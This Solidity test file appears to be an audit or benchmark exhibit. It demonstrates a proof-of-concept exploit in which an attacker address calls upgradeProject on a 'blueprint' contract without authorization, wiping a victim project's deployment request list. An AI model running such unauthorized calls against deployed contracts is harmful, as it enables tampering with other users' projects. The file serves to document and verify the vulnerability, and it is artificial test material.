// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L09_r1 is ExhibitHarness {
    address victim = address(0xBEEF);
    address attacker = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project with a deployment request
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "serverURL"
        );

        // Worker accepts the request and submits proof
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");

        // Before attack: project has a deployment request
        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(projectId);
        assertGt(beforeIds.length, 0, "deployment request should exist");

        // Attacker calls upgradeProject without authorization
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // After attack: project's requestDeploymentID is reset, deployment list empty
        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(projectId);
        assertEq(afterIds.length, 0, "deployment request should be reset");

        // Existing deployment proof remains accessible (limited impact)
        assertEq(blueprint.getDeploymentProof(requestID), "proof", "existing proof should remain");
    }
}
